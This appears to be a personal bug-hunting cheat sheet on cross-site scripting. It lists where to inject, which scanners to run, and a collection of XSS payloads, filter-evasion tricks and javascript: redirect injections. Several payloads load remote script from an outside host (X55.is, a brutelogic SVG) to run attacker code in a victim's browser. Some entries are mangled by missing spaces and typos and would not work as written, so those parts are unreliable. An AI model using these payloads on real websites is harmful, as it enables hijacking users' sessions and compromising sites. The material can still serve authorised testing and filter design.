# XSS in peace

injection points::
1. look for params using **param_miner in burp** ,, **arjun** ,, **paramspider** [need to test this]
2. Inputs
3. in the contact us / support chat [xss.report]
4. User-Agent ,, x-forwarded
5. images,,  pdfs,,  files
6. cookies
7. paths and directories

XsStrike
▪dalfox
Kxss from github
knoxss.me [paid gem][review HS module on using it]

if mirrored/reflected:
test'><script>alert()</script><!--             ,, original::
<input value='test'>      <script>alert()</script>     <!--'>

---

note regarding previous :  script and alert are usually filtered nowadays
alt::
<svg/Onload=confirm``>

<imgsrc=javascript:prompt``>

test"><imgsrc=x on0x=1 onerror=print``>

'-alert(1)-'                                                               - if id

'/alert(1)//

<ImgSrc=OnXSSOnError=confirm(1)>                - img -> IMG      or svg -> SVG

<Base Href=//X55.is?                                          - instead of the source of a pdfor pic give it this one

</Script><Script Src=//X55.is?

<SvgId=//X55.is OnLoad=import(id)>

<ImgSrc=//X55.is OnLoad=import(src)>

<script Src=https://www.googleapis.com/customsearch/v1?callback=alert(1)>

---

In the urlif https://example.com?redirect=
▪
Then you can inject::
▪
JavaScript:confirm()
▪
JavaScript:alert()
JavaScript://%250Aalert(1)//?1
▪
JavaScript://%250A1?alert(1):0
▪
JavaScript://%E2%80%A9alert(1)//?1
▪
/file.svg?url=https://brutelogic.com.br/poc.svg

To bypass thefilters , canchange the format
<ScRiPt>alert(1);</ScRiPt>
<object data="JaVaScRiPt:alert(1)">
<imgsrc=x OnErRoR=alert(1)>

▪
If the filter strips the word script then can put it two times as:
▪
<scr<script>ipt>alert(1);</scr<script>ipt>

---
